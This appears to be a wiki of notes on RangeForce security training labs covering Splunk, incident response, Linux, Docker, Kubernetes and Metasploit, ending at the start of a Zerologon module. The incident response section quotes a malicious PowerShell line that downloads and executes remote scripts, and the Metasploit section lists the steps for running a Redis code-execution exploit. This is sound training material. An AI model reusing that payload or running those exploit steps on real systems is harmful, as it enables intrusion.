Welcome to the rangeforce wiki!

### PREREQUISITES

Foundational development concepts
Foundational IT concepts
Fundamental knowledge of Windows Operating Systems
Foundational knowledge of information security concepts
Understanding of how to install and configure software and solutions in Linux and Windows
Foundational web application development knowledge

### LEARNING OUTCOMES

Understand how to leverage log files to help find threats
Understanding of Docker networking and security
Understanding of Kubernetes is used to manage clusters and containers
Gain hands-on experience with popular cybersecurity tools like Splunk, WireShark, and Nmap.

### Red Team
Ethical hackers friendly to your organisation, finding holes that malicious individuals
could exploit. Vulnerability exploitation, PenTesting, Black Box Testing, Social Engineering, WebApp Scanning.

### Blue Team
Responsible for protective measures within an organisation. Infrastructure protection, mitigation,
Incident Response(IR), Operational Security, Threat Hunters, and Digital Forensics.


### Splunk: Basics

Overview
Introductory Splunk module for introducing navigation and basic searches.

NICE: SP-ARC
NICE: OV-TEA
NICE: PR-INF
NICE: SP-TRD
NICE: PR-CDA
Logging
NICE: OM-NET
Splunk
SIEM

**Content**

Splunk is a tool that captures, indexes, and correlates real-time data which can then be used to generate graphs, reports, alerts, dashboards, and visualizations.

In this module, you will learn how to use a Splunk instance which is fed by web transaction, database activity, and system security logs. You will also get familiar with this data as well as the search capabilities that Splunk has to offer.

**LEARNING OUTCOMES**

Navigation and perform basic searches in Splunk.

[Splunk Fundamentals 1](https://www.splunk.com/en_us/training/free-courses/splunk-fundamentals-1.html)
You are a new systems and security operations analyst at Buttercup Games. Your company has a Splunk instance which is fed by web transaction, database activity, and system security logs. You need to get familiar with this data as well as the search capabilities that Splunk has to offer.

### Windows-Process Injection IR (Splunk)

Investigate malware running on a Windows workstation.
This course will show you how a combination of sysmon logging and a SIEM like Splunk can be use to gather information about suspicious activity and track down the source of the problem.

**LEARNING OUTCOMES**
Understand how to use Splunk to investigate malware attacks

There is a malware infestation in Contoso.Azure domain. Fortunately, Sysmon is running on the desktop and log files are accessible in your SIEM. You are on a hunt now — it is your job to track down the latest offender.

_**Investigation**_
First, you have to investigate the situation.

_**Stop The Process**_

Stop-Process -Name "spoolsv"

You stopped the hoarding for the moment. Now you need to install a more extensive Sysmon template to track down the source.

_**Gather More Information**_
The senior specialist mentioned that a more sophisticated Sysmon template, based on an open source project by SwiftOnSecurity, has been made available.
`sysmon -c <config file>` to update the running config of sysmon

_**Investigate the Source**_
_**Find the Second Infected Process**_

```
powershell.exe -ep bypass -w 1 -Command "Start-Job { IEX (iwr http://192.168.0.254/get-catz.ps1 -usebasicparsing)} ; while (!(C:\Tools\SysinternalsSuite\Sysmon.exe -accepteula -c | Select-String -Pattern 'google')) { Start-Sleep 2 } ; Start-Sleep 3 ; (IEX (iwr http://192.168.0.254/get-dogs.ps1 -usebasicparsing))"
```
_**Find the Source**_
* https://www.gngrninja.com/script-ninja/2016/5/29/powershell-getting-started-part-10-jobs
* https://devblogs.microsoft.com/scripting/table-of-basic-powershell-commands/

_**Cleanup**_

### Linux Execution Context

Computer systems balance many different tasks simultaneously. Tasks are grouped into processes that run at various permission levels on various systems. Every time you ask a computer to do something, it is important to be aware of what exactly is going on — which user is running the processes, on which system, out of which directory, etc.

This module lays the foundations for understanding these concepts and how they translate to the real world.
Command Prompt
A key method for interacting with an operating system is doing it via the Command Line Interface (CLI). Although it is often associated with older operating systems and now largely replaced by graphical elements, it is still a very important method for performing a variety of system management and application tasks.
Current User
Linux is a multi-user OS that allows several people to be logged in at the same time.

The whoami command will print out the name of the user that is currently logged in. The id command will show additional details, including the user ID, the numeric value Linux uses to internally track user access.


Hostname
The hostname command displays the machine's name, DNS (Domain Name Service) name, and the IP address. It can be used to change the hostname of your machine to a new one. This is important to note because each unique system has access to different resources, runs different services and likely has different user access permissions, so you need to make sure commands are being run on the correct system.

Directory Navigation
You previously learned how to localize yourself into a Linux machine using pwd. It's important to understand that the shell treats the current working directory as a default location where file operations will take place.

This means that if you are trying to create, delete, or modify a file, the shell will assume that these commands should be executed in your current directory, unless you specify otherwise. It is important to keep an eye on your current directory to avoid accidentally changing or deleting the wrong thing!

The cd (change directory) command will change the working directory. To separate directories, use /. So if you want to change to another directory /var/logs, you need to type cd /var/logs.

A forward slash / by itself or at the beginning of a path refers to the root directory, the base of all other directories. So if you type cd / the shell will change the working directory to the root directory aka /.

You can use .. to go up to the parent directory. If you are at /etc/fonts and type cd .. you go up to /etc. You also can have more than one .. like cd ../.. to move back multiple directories.

Bash Prompt
Throughout the steps in this objective, you may have noticed that each line in the terminal starts with a bit of text called a prompt. The prompt automatically displays the parameters of the current execution context. This is a helpful default of many Linux systems, but may not be configured or supported on all.

The general format of this prompt is:

username@hostname:path $
As you continue through this module, take note of how these values change. You will sometimes see the current path indicated as a ~ which is just an alias value for the current user's home directory.

User Permissions
A regular unprivileged user on Linux can read most files and execute existing applications, but is generally prevented from making system-wide changes or altering files owned by other users. This is a security measure to guarantee that a regular user will not harm the system files or files from other users.

Two key files on all Linux and Unix systems are /etc/passwd and /etc/shadow. The passwd file contains information about users and the shadow file contains hashes that are used to authenticate users.

Authenticating With sudo
As you could see, regular users don't have enough rights to do many things. Inevitably you'll face some situations where commands need to be run with more privileges. These are typically handled by elevating your normal user to root or super user privileges. As the name suggests, this user can do everything a regular user can't, including deleting or modifying any file or directory on the system.

To change your execution context to the higher access levels in Linux, use the sudo (switch user and do something) command.

Interactive Privileged Prompt
Notice that running commands prepended with sudo does not alter your shell prompt since commands will continue to run under your regular user without it. However, there are cases where it is helpful to change the privileges of the entire session with sudo -i. All commands entered after this will run by default with root privileges so be careful!

To return to the normal user context, type exit.

Executing Remote Commands
So far, everything you have done was just on your desktop system. This is basically same as viewing this with GUI. Linux also has a robust mechanism for executing commands on other systems using the SSH (Secure SHell).

SSH to Server
Your network contains another system called server. It also contains an account called student with password student.

You can log into server using SSH as follows:

ssh server

Non-Interactive Login Shell
In addition to opening interactive sessions on a remote host, you can also send commands to other machines using a non-interactive login shell.

This is most often used by automated processes but sometimes you need to extract information from the machines and this can be very helpful.

Privileged Execution via Remote Access
You can also execute remote commands with escalated privileges using sudo, similar to what you saw on the desktop.


Installing packages
sudo can also allow you to install new software packages on Linux systems. The systems in this module are both Ubuntu. This is a Linux distribution that uses the apt command to manage installed software, but there are other methods on other system types.

In this certain case, you discover that you need the tree command on the server. There is an APT package called 'tree', which provides this application.

### Introduction to Regular Expression
Understand the basics of simple regular expressions

Billionaire Matt Matteson has hired you to create the website for his latest idea. He wants to have a place where all the Matts could gather and exchange their thoughts and experiences. As a hired developer, it is your job to give the client what they want.

He has sent you all his requirements for the site, including the registration form and description for necessary fields that need to be included in said form.

You are now looking into ways of validating the format of these fields and find yourself face to face with regular expressions.

Regex Introduction
A regular expression (also known as regex or regexp) is a sequence of characters that define a pattern. These patterns can be used in find and/or replace algorithms, or for input validation.

Regexes have their own syntax and they follow a certain structure. Here's a list of the basic special characters you need to know:

/ : All regexes are enclosed within forward slashes to indicate where they begin and where they end.
^ : The circumflex accent matches the beginning of the string or the beginning of the line. This means your pattern will not match anything that has any text before it. Example: /^Once upon a time/ will match any line beginning with that sentence.
$ : The dollar sign matches the end of the string. The opposite of the ^. Example: /ation$/ will match any line ending with the string "ation".
[] : Brackets are used to match a single character from the list enclosed in them. For example, /[abc]/ This will match either a, b or c. Regexes accept ranges of letters as well, such as a-z or d-m, and even several ranges like [a-f0-6] (a to f and zero to 6).
* : An asterisk acts as a quantifier to specify that the preceding character may appear 0 to n times. Example: /[ab]\*/ will match abab, aaaaaaa, but it will also match an empty string.
+ : Plus sign is similar to *, except that the preceding character has to appear at least once, meaning it will match the same strings as the previous example, except for the empty string.
{}: The braces are used when you want to specify the number of times the preceding character should appear. Writing a single number within braces will match the strings that contain the preceding character or pattern that exact amount of times. Braces can also include ranges. If you want a string that contains 4 to 8 characters, you can use {4,8} to validate it.


### Cloud Security - Shared Responsibility 
Understand the public cloud shared responsibility model. Understand what portions of the shared responsibility model fall on either party of the model.

Shared responsibility in the public cloud realm is an incredibly important, yet often overlooked model of responsibility that falls on the organization using the public cloud. Part of the shared responsibility model is the information security measures that must be in place in order to meet the terms and conditions of the public cloud.

After completing this module, the learner will have a greater understanding of the public cloud shared responsibility model and its importance while using public cloud infrastructure.


What is the Shared Responsibility Model?
Simply put, the shared responsibility model is an agreement between an individual or organization and a public cloud provider (e.g. AWS, Azure, GCP, Oracle). What is included in the agreement is actually quite simple. The public cloud provider takes the responsibility of ensuring that the environment is available and provides a stable platform for your applications and virtual machines to run, and the organization or user is responsible for securing all data and applications that are hosted on that public cloud platform.

Each public cloud provider will have their own version of the shared responsibility model, and it is extremely important that you review what you, or your organization, is responsible for according to that agreement. The most commonly asked question when it comes to the shared responsibility model is “where and when did I agree to it?”. The SRM was agreed to upon the acceptance of the terms and conditions of the public cloud vendor when initially signing up for the platform.

Public Cloud Vendor Responsibilities
According to the shared responsibility model, there are specific items that the public cloud vendor is responsible for. This will vary depending on vendor, but the common items that the public cloud vendor is responsible for include:

Hardware and infrastructure
Physical security of the data centers where instances/applications are hosted
Network connectivity to the cloud
Compute, storage, and database availability as a service
Think of these items as having the responsibility “of” the cloud, meaning that the vendors are responsible for the cloud existence and uptime.

Here are links to the individual public cloud providers documentation on shared responsibility model:

Amazon Web Services (AWS): https://aws.amazon.com/compliance/shared-responsibility-model/
Google Cloud Platform (GCP): https://cloud.google.com/security/best-practices
Microsoft Azure: https://docs.microsoft.com/en-us/azure/security/fundamentals/shared-responsibility

Organization Responsibilities
Again, all of the public cloud providers are slightly different, but the general consensus is that the organization that is using a public cloud environment will need to take adequate measures to protect their assets that are hosted/running in the cloud. This includes things like:

Compute instances (VMs)
Storage
Serverless code
Containers
Virtual desktops (VDI)
When it comes to protecting these assets in the cloud, the key is to ensure that you are protecting the cloud data just as well as you are protecting the data that you have on-premises. This includes such things as antivirus protection, server protection, intrusion detection and prevention, and container security platforms. With that in mind, it is advisable that organizations look at their current on-premises security platform vendors to see if they have cloud-capable offerings, or if their current security platforms will work in the cloud as well.

Consequences for Violation of the Shared Responsibility Model
There are literally hundreds of horror stories about the evil public cloud vendors who “just deleted my stuff for no reason” all over the internet. The fact of the matter is that the public cloud vendors can take almost any action necessary to protect themselves from breach and/or liability. When an organization fails to hold up their end of the shared responsibility model, the cloud vendor will likely take action. This can range from reminders and warnings via email, to locking of all of your data until you contact them to lay out a plan for remediation, to deletion of your data and all of your organization accounts.

This is why some organizations are taking longer to migrate their data/applications into the public cloud...they are afraid of losing their data due to a breach of the shared responsibility model. While it is smart to be on-guard about the shared responsibility model, its more important to work with your public cloud providers to ensure that you are meeting your end of the agreement. Every single public cloud provider will work with your organization to ensure that you are compliant with their terms and conditions, and even assist to some degree (if it is a configuration issue with the cloud settings themselves).

Some examples of shared responsibility model non-compliance/consequences include:

Failing to keep antivirus software and agents up to date causing a system to become compromised; which, in turn, the system was converted into a spambot. The cloud provider terminated the instance in question, and all data on that instance is lost.
Failing to keep sufficiently strict inbound security rules for your entire cloud environment, allowing a threat actor to spin up multiple instances of bitcoin miners. The cloud provider suspended your entire cloud infrastructure until the security rules are correctly implemented and the bitcoin miners have been removed from your cloud environment.
Repeated failures of your cloud security measures have caused the physical infrastructure of the cloud environment to become overwhelmed and potentially compromised. The cloud provider has frozen all instances and placed all data from your environment in an isolated /secured storage repository due to non-compliance. Your organization is also potentially banned from that cloud provider for the foreseeable future.

### Docker Introduction

Docker is a software platform for building applications in small and lightweight execution environments called containers, which are isolated from other processes, operating system resources and the kernel. The concept of containerization has been around for some time, until docker, an open source project launched in 2013, helped to popularize the technology.

In this module, you will learn the basics of Docker, including:

how to install Docker;
how to install a Docker image;
how to run a Docker container;
how to execute commands in a Docker container.

LEARNING OUTCOMES

Knows how to install Docker.
Knows how to install a Docker image.
Knows how to run a Docker container.
Knows how to execute commands in a Docker container.

Docker Basics

Docker is a software platform that’s used for building applications in small, lightweight execution environments called containers. Containers are isolated from other processes, operating system resources and kernels. They are assigned resources that no other process can access, and they cannot access any resources not explicitly assigned to them. The concept of containerization has been around for some time, but practical applications were few and far between. Then came, Docker, an open source project launched in 2013, that helped to popularize the technology. Originally built for Linux OS, Docker became a multi-platform solution, broadening its applicability and catalyzing the microservices-based approach in development which has been widely embraced over the past several years.

Different than Virtualization
Docker containers are similar to virtualized machines in some ways, including their resource isolation and allocation, and their ability to be copied to any location on any operating system without losing their functionality.

Yet Docker containers are different than virtual machines in several ways.

First, Docker is a tool intended for data processing and is not meant to be used for data storage (for data storage you will have to use mounted volumes). Every Docker container has a top read/write layer, and once a container is terminated - both the layer and its content are deleted. Also, Docker Images use a different approach to virtualization and contain a minimal set of everything needed to run an application. That includes: code, runtime, system tools, system libraries and settings. Another difference is that since containers don’t have a common OS, they take up less space than VMs and boot much faster.

Images and Containers

A Docker Image is a set of stacked layers, each of which represents an instruction from the Dockerfile. A Dockerfile is a text document that contains all the commands users can call in the command line interface to assemble an image. This lets users create automated builds that execute several command-line instructions in succession.

When the command docker images is run, the user gets a list of the names and properties of all locally present Images.
```terminal
REPOSITORY            TAG            IMAGE ID             CREATED             SIZE
ubuntu                latest         3556258649b2         10 days ago         64.2MB
```
The key fields of the list include the following:

Repository - This is the name of the repository where you pulled the Image from. If you plan to push the Image, this name must be unique. Otherwise, you can store the Image locally and name it however you want.

Tag - Tags are used to convey information about the specific version of the Image. It is an alias for the Image ID. If no tag is specified, then Docker automatically uses the latest tag as a default.

ImageID- This is a locally generated and assigned Image identification.

A Docker Container is a running instance of the Docker Image. When a user creates a new Docker Container, he or she adds a new writable layer on top of the underlying layers. This layer is often referred to as the container layer. All changes made to the running container, such as writing new files and modifying or deleting existing ones, are added to this thin writable container layer. Multiple containers can be run out of one Image.

To list running containers, use the `docker ps`. To generate a list of all containers (including terminated ones), use the `docker ps -a` command.
```terminal
CONTAINER ID        IMAGE        COMMAND             CREATED           STATUS                PORTS        NAMES
626b43558b2         ubuntu       "/bin/bash"         6 minutes ago     Up 10 seconds                      xenodochial_leakey
```
In the output above, the most important fields for a Container are:

Container ID - is a unique, locally assigned identifier for the Docker container.

Names - human-readable name for the Docker Container.

Running Containers
A container is a process that runs on a local or remote host. To run a container use: `docker run`. With the run command a developer can specify or override image defaults related to:

Detached -d or foreground running
Container identification --name
Network settings
Runtime constraints on CPU and memory
Stopped containers can be restarted with the docker start command.

Processes
Now, let’s look inside the Docker Container. Directories in the Container are organized by the File Hierarchy Standard, which defines the directory structure and directory contents in Linux distributions. Containers only exist while the main process inside is running. In the Docker container, the main process always has the PID=1. You can start as many secondary processes as your container can handle, but as soon as you stop the main process it will terminate the entire container.

Registry
The place to store and exchange Images is called Docker Registry. The most popular registry is the Docker Hub. Before you Docker any service, it’s a good idea to visit the Hub first and see if it already exists.

Registry is a centralized platform for storage and exchange of Images for developers and computers with a single command. Note that Registry does not store running Containers, but only the Docker Images.

To download an Image from the Hub, use: `docker pull [image name]`

To upload an Image to the Hub, use: `docker push [image name]`

In addition, the Docker Hub includes a valuable feature for learners, It’s a presentation of the Dockerfile along with an explanation of how developers can use it to learn how to create their own Images.

Dockerfile
Before attempting to write a Dockerfile, a sensible prerequisite is to learn the basic instructions. Usually, a Dockerfile consists of lines of code like these:

## Comment
INSTRUCTION arguments
The syntax is not case-sensitive, so it’s not mandatory, but converting the instructions into upper-case text makes it more easy to distinguish those elements from the arguments. Here is a Dockerfile example:
```terminal
FROM ubuntu:18.04
COPY . /app
RUN make /app
CMD python /app/app.py
```
FROM
FROM - This is the only mandatory instruction. It initializes a new build and sets the Base Image for following instructions. The specified Docker Image will be pulled from the Docker Hub registry if it does not exist locally.

Example:
FROM debian:cosmic - pulls and sets the debian image with the tag cosmic

COPY
As its name indicates, the COPY instruction copies files and directories from the base OS and adds them to the filesystem of the container.

Example:
`COPY /project /usr/share/project`

Note that the absolute path refers to an absolute path within the build context, not an absolute path on the host. If COPY /users/home/student/project /usr/share/project is used then the dockerfile will produce an error that /users/home/student/project does not exist because there is no subdirectory users/home/student/project.

RUN
The RUN instruction executes any commands in a new layer on top of the current image.

CMD
The main purpose of CMD is to provide default values for an executing container. There can only be one CMD instruction in a Dockerfile. If you list more than one CMD then the last CMD will take effect.

For those wanting to learn more about instructions, more information is available in Docker Docs.

Docker Networking
Docker is an excellent tool for managing and deploying microservices. Microservice architecture is increasingly popular for building large-scale applications. Rather than using a single codebase, applications are broken down into a collection of smaller microservices. One of the reasons Docker containers and services are so powerful is that you can connect them together.

Docker’s networking subsystem is pluggable, using drivers. Several drivers exist by default, and provide core networking functionality. These include:

Bridge: The default network driver, it is usually used when applications running in standalone containers need to communicate.

Host: The host network mode is for standalone containers. This removes the network isolation between the container and the Docker host, enabling use of the host’s networking directly.

Overlay: The overlay network driver connects multiple Docker daemons and enables swarm services to communicate with one another.

Macvlan: The macvlan driver allows developers to assign a MAC address to a container, making it appear as a physical device on a network.

none: The none flag disables all networking for the specified container.

Create networks
To create the network, a developer need not use the --driver bridge flag since it’s the default, but this example shows how to specify it. When you create a network, Docker creates a non-overlapping subnetwork for the network by default. You can override this default and specify subnetwork values directly using the --subnet option, additionally, you also specify the --gateway. On a bridge network you can only create a single subnet.

`$ docker network create --driver bridge --subnet [subnet] --gateway [gateway] [network name]`

To connect containers to a network, developers need to use the --network flags. On a user-defined networks, developers can also choose the IP addresses for the containers with --ip and --ip6 flags when they are started. A container’s ports can also be bound to a specific port using the -p flag. Only one network connection is allowed when using the Docker run command. So, if they need to connect to other networks, developers can do that subsequently using the Docker network connect command. Here’s an example:

`$ docker run -dit --name [container name] --network [network name] --ip [ip] -p [host:docker] [image name]`

`$ docker network connect [network name] [container name]`
Conclusion
With Docker, it is really easy and straightforward to install, test and run software on almost any computer, such as a desktop, a web server or a cloud-based platform. Another stand-out characteristic of Docker is how it handles the development of a single application using a suite of microservices. Those are the increasingly popular - small services, each of which runs their own process and can communicate with other such services using lightweight mechanisms. So, if you are developing multiple applications and want them to interconnect, then Docker is a good option for you to consider. And the repository of free public Docker images and comprehensive documentation will make it easier for beginners.

Command Execution
Since you have running Containers in the background you can execute commands and run processes inside the Containers with exec. The docker exec command runs a new command in a running container.

$ docker images
$ docker pull ubuntu
$ docker run --name sofT -it ubuntu
$ docker ps -a

$ docker exec imagename command
$ docker start imagename -d
$ docker run imagename

### Kubernetes Introduction

Kubernetes, commonly called k8s for short, is an open-source container orchestration system used to automate, scale, and manage application deployment. Originally a project maintained by Google (which was open-sourced in 2014), the Cloud Native Computing Foundation has since taken over the maintenance of Kubernetes.

Nowadays all cloud services have a Kubernetes-based platform, infrastructure as a service (PaaS or IaaS), or their own Kubernetes Engine, where Kubernetes can be deployed or used.

In this module, you will learn the basics of Kubernetes, including:

How to install Kubernetes.
How to execute Kubernetes commands.
How to create Pods.
How to delete Pods.

A Kubernetes deployment always creates a cluster, which consists of a set of worker machines, called nodes, that run containerized applications. Worker nodes are responsible for hosting the Pods, whereas the control plane is responsible for managing the worker nodes, as well as Pods inside a cluster. The control plane is usually configured to run multiple nodes in order to achieve greater availability. The diagram below is a representation of a Kubernetes cluster with all of its component parts.

K8s

Control Plane Components
The control plane’s components monitor the cluster to ensure that the desired state is reached. It also can initiate action to directly affect the cluster (such as scheduling changes and responding to cluster events) if the actual state differs from the desired state.

kube-apiserver - The API server is a component of the Kubernetes control plane that exposes the Kubernetes API. The API server is the front end for the Kubernetes control plane.

etcd - Key-value storage used by Kubernetes to store cluster data.

kube-scheduler - control plane component that watches for newly created Pods with no assigned node, and selects a node for them to run on.

kube-controller-manager - A control plane component with the task of running controller processes, which start off as single process but are then compiled into a single binary and process to reduce complexity.

These controllers include:

Node controller - Monitors nodes and responds if any nodes go down.
Replication controller - Ensures that the correct number of pods is running for every replication controller object.
Endpoints controller - Responsible for populating the Endpoints object (joins Services & Pods).
Service Account & Token controllers - Responsible for creating default accounts and API access tokens for new namespaces.
Node Components
Node components run on every node and have different functions to maintain running Pods:

kubelet - Agent running on each node, ensuring that containers are running in a Pod.
kube-proxy - Network proxy running on each node, implementing a part of the Service concept and maintaining network rules.
Container runtime - Responsible for running containers.
Add-ons
Add-ons introduce new features to clusters via the use of Kubernetes resources - a list of available add-ons can be found here.

DNS
In addition to the already existing DNS servers in an environment, a cluster DNS server is required to serve DNS records to Kubernetes services. This is automatically handled by Kubernetes.

How does DNS work inside Kubernetes?
DNS names are assigned to each service in the cluster as well as the DNS server. The Pod’s own namespace and cluster’s default domain is by default included in Pods’ search list. Consider the following example.

Let’s assume that a service named rangeforce is present in the prod namespace. Pod A is in the prod namespace and Pod B is in the dev namespace. Pod A can look up the service with a DNS query rangeforce, whereas Pod B’s DNS query will be rangeforce.prod - notice the namespace added at the end.

Most important add-ons:**
dns: Deploy DNS. This add-on may be required by other services. So, the recommendation is to always enable it.
dashboard: Deploy Kubernetes Dashboard, a web interface for managing applications within clusters.
storage: Create a default storage class using the hostpath-provisioner to point to a directory on the host.
ingress: Create an ingress controller.
gpu: Expose GPU(s) to Kubernetes via the nvidia-docker runtime and nvidia-device-plugin-daemonset.
istio: Deploy the core Istio services.
registry: Deploy a docker private registry exposed on localhost, port TCP/32000. The storage add-on is activated as part of this add-on.
Kubernetes Cluster Installation
A developer or sysadmin can run K8s locally at his or her machine. It’s a good way to check out what Kubernetes has to offer. There are many different ways for users to set up their Kubernetes clusters. But as they learn new things, it’s important to stay focused on the basic things they learned as beginners.

For example, they always need to take the following things into account when choosing their setup options:

What will the RAM utilization be?
Can it be easily shutdown?
Can it be easily reset?
Can it be easily used on local machine?
One simple way is using MicroK8s which is from Canonical, the company that makes Ubuntu, but it works on any Linux distribution. MicroK8s is perfect for:

Developer workstations
IoT
Edge
CI/CD
MicroK8s provides a stand-alone K8s that is compatible with the Kubernetes managed services offerings provided by Google, Amazon and Azure.

To install it, developers and sysadmins can use sudo snap install microk8s –-classic to get the latest version of MicroK8s. They can add –channel at the end of the install command to choose a specific version, as the example below shows:

sudo snap install microk8s --classic --channel=1.18/candidate
The full list of available channels that developers can choose from is available via the snap info microk8s command.

MicroK8s comes with Kubernetes add ons built in, which developers can enable or disable at any time using the microk8s.enable and microk8s.disable commands. To see the list of all available add-ons, as well as those currently enabled, use the microk8s.status.

Integrated Commands
There are many commands that ship with MicroK8s that you should explore at your own convenience:

microk8s.status: Shows the status of Micro8ks and enabled add-ons.
microk8s.enable: Enables an add-on.
microk8s.disable: Disables an add-on.
microk8s.kubectl: Interact with Kubernetes.
microk8s.config: Shows the configuration file.
microk8s.istioctl: Enables interaction with Istio services, provided that the Istio add-on is turned on.
microk8s.inspect: Inspects the MicroK8s installation.
microk8s.reset: Resets the infrastructure to a clean state.
microk8s.stop: Stops all Kubernetes services.
microk8s.start: Starts MicroK8s after it has been stopped.
MicroK8s kubectl (Kube Control)
MicroK8s has its own version of kubectl for interacting with Kubernetes. So, developers can run a range of commands to monitor and control Kubernetes.

In order to prevent conflicts with any existing installs of kubectl, MicroK8s uses a namespaced kubectl command.

To configure an alias for the kubectl command, simply append the following line to ~/.bash_aliases:

alias kubectl=microk8s.kubectl
Enabling kubectl Autocompletion
kubectl autocompletion can save you a lot of typing and can help you format your commands.

To configure kubectl bash completion, a developer needs to append to ~/.bashrc like this:

echo "source <(kubectl completion bash)" >> ~/.bashrc
Kubernetes Run, Create and Apply
Run, Create and Apply are the most common command line tools to interact with Kubernetes. But there are lots of options with Kubernetes and there are lots of ways to do the same thing. That’s because Kubernetes, unlike some of the Docker tools, comes very unopinionated and allows you to do things in various ways to fit your workflow and your team’s preference. The challenge with that is often knowing what to do. So, that requires a little more investment in learning the tools and here you will be able to achieve that.

kubectl
Kubernetes uses the kubectl command line tool, which allows developers to run commands against Kubernetes clusters.

Use the syntax below to run commands to Kubernetes:

kubectl [command] [TYPE] [NAME] [flags]
Where command, TYPE, NAME, and flags are:

command: Specifies the operation developers want performed on one or more resources. For example: get, describe, delete.

TYPE: Specifies the resource type. Resource types are case-insensitive, so developers can specify plural, singular, abbreviated forms. For example:
kubectl describe pod range-pod1
kubectl describe pods range-pod1
kubectl describe po range-pod1
NAME: Specifies the name (case-sensitive) of the resource. If no name is inserted, details for all the resources are displayed, for example kubectl get pods.
You can perform operation on multiples resources at the same time, you can specify each resource by type and name or specify one or more files:

To group same type resources on one line command:
Example: kubectl get pod range-pod1 range-pod2

To specify resources types individually:
Example: kubectl get pod/range-pod1 replicationcontroller/range-rc1

To specify with one or more files:
Example: kubectl get pods -f ./range-pod1.yaml -f ./range-pod2.yaml

flags: Flags are optional. You can use a -w or --watch to create a watch command.
Caution: Be aware that specified flags override default values and any corresponding environment variables.

Kubectl Quick Reference:
kubectl run – After version 1.18 only creates Pods

kubectl create – Create some resources via CLI or YAML

kubectl apply – Create/Update anything via YAML

Creating Pods - kubectl run
In March 2020, Kubernetes 1.18 came out, and the kubectl run syntax and functionality had been changed. Now kubectl run can no longer create deployments, jobs, cronjobs, services, etc. They now only create Pods.

kubectl run usage:

kubectl run NAME --image=image [--env="key=value"] [--port=port] [--dry-run=server|client] [--overrides=inline-json] [--command] -- [COMMAND] [args...]
Start an Apache Pod

kubectl run my-apache --image=httpd
Start an Apache Pod version alpine, and let the container expose port 8080

kubectl run my-apache --image=httpd:alpine --port=8080
As kubectl run command now only creates Pods, developers or sysadmins will use it mostly for some quick things or run some tests to validate your deploys.

Running a single ephemeral Pod with a bash shell:

kubectl run <pod-name> --rm -it --image <image-name> -- bash
This command will create a Pod with a bash for the developer to ping, curl or do any other kind of test. When he or she exits the bash, the Pod will be removed from their cluster.

Deleting objects - kubectl delete

kubectl delete command deletes resources by filenames, stdin (standard input), resources and names, or by resources and label selector.

Here you can have a deepest knowledge on how to add more depth on your commands.

kubectl delete usage:

kubectl delete ([-f FILENAME] | [-k DIRECTORY] | TYPE [(NAME | -l label | --all)])
Delete a Pod with a minimal delay

kubectl delete pod <pod-name> --now
Force delete a Pod

kubectl delete pod <pod-name> --force
Delete Pods and Services with same names “range” and “force”

kubectl delete pod,service range force
Delete all Pods

kubectl delete pods --all
Creating a Deployment/Objects - Kubectl create
With kubectl create command, you can create resources via CLI or YAML which gives you more flexibility.

The diagram below shows how objects are created inside a Kubernetes Cluster:

K8s

kubectl create usage:

kubectl create <objecttype> [<subtype>] <instancename>
Some object types have subtypes - additional configuration options that can be specified in the kubectl create command. The Service object has multiple subtypes, some of them being ClusterIP, LoadBalancer and NodePort.

Create a Service with subtype NodePort

kubectl create service nodeport <myservicename>
In the above example, the create service nodeport command is called a subcommand of the create service command.

Use the -h flag to find the arguments and flags supported by a subcommand:

kubectl create service nodeport -h
Create a new deployment with name “my-deploy”

kubectl create deployment my-deploy --image ubuntu
Viewing and Finding Resources
You can use the kubectl get and kubectl describe to help you view and find some valuable information about Kubernetes objects.

Here are some command that can be useful for your debugs.

List all Services in the namespace

kubectl get services
List all Pods in the namespace

kubectl get pods
List all Pods in the current namespace, with more details (like IP address)

kubectl get pods -o wide
List a particular Deployment

kubectl get deployment
Verbose output about a specific Node

kubectl describe nodes my-node
Verbose output about a specific Pod

kubectl describe pods my-pod
Conclusion
Kubernetes is the most flexible and widely adopted container orchestration system on the market today. It is a very powerful but complex system – and being forewarned is to be forearmed.

### Metasploit Basics

The Metasploit Framework is one of the most useful testing tools available to security professionals. Using Metasploit, you can access disclosed exploits for a wide variety of applications and operating systems. You can automatically scan, test, and exploit systems using code that other hackers have written.

In this module, you will learn how to run a simple Metasploit module against a vulnerable Redis server.

You are a system engineer at a paper company called Neat Sheets. Recently, the development department requested a Redis installation on one of the servers, as it is developer friendly and it supports a large variety of programming languages. They say that it is also really fast and that fact piqued your interest as well.

Your first choice was to install Redis version 5.0.7, but a colleague informed you that this version might be vulnerable to arbitrary code execution. You trust him but you decide to see if it is actually doable. You heard that there is an application called Metasploit out there that is perfect for exactly these cases.

Since you are running Kali Linux, it is already installed and ready to be used.

Introduction
As with any new application, you want to start with testing its capabilities.

First off, launch Metasploit by running this command in your terminal:

msfconsole

Your terminal prompt changed to msf >.

Next, you can run help to see the help menu. This will show you the list of all available commands.

Note: You can use the ctrl + shift + f combination to find a string inside the terminal data.

Correct	
Which command gets the value of a global variable?

getg

Which command routes traffic through a session?
route

Which command searches module names and descriptions?
search

Module Search
Now that you know what different commands you can use in Metasploit, it is time to choose the right module to test your Redis server.

You can run search to look for modules if you already have an idea of what you want to do. For example, this command will search for exploits and scripts related to MySQL:

search mysql

You can also run help search to display the filters that can be used with search. For example, you can search by the CVE year, platform name, or module type.

search cve:2009 type:exploit

Using a Module
After selecting the module, you just need to set the variables and you can start exploiting.

You can do this by running use to select the chosen module:

use exploit/linux/redis/redis_replication_cmd_exec

Now you have to configure framework options and parameters for the module using set. For example, to set the target host for exploitation, you can run:

set RHOSTS <host address>

You will need to do this for LHOST, RHOSTS, and SRVHOST variables with set to specify the source and target IPs found below:

set lhost 192.168.6.1
set rhosts 192.168.6.2
set srvhost 192.168.6.1
Finally, execute the exploit command to run the exploit.

exploit
In Metasploit, LHOST, RHOST, and SRVHOST are some of the most commonly used variable names. LHOST refers to the IP of your machine, which is usually used to create a reverse connection to your machine after the attack succeeds. RHOST (or RHOSTS for some modules) refers to the IP address of the target host. SRVHOST is where the module will connect to download additional payload elements.


### CVE-2020-1472 Zerologon

Zerologon is the human name for a vulnerability in the Microsoft's Netlogon process that is officially identified as CVE-2020-1472. It’s called Zerologon since there is a flaw in the logon process — the initialization vector that should always be a random number is set to zeros. This allows an attacker to target Microsoft AD domain controllers and impersonate any computer.

Here, we will walk you through exploiting Windows Domain Controller with Zerologon to give you some hands-on experience.

LEARNING OUTCOMES

Understand how Zerologon POC works.

In September 2020, Secura published details of a critical severity security vulnerability in Windows Server. This vulnerability allows an attacker with network access to a Domain Controller (DC) to obtain Domain Administrator access on that machine.

Vulnerability Overview
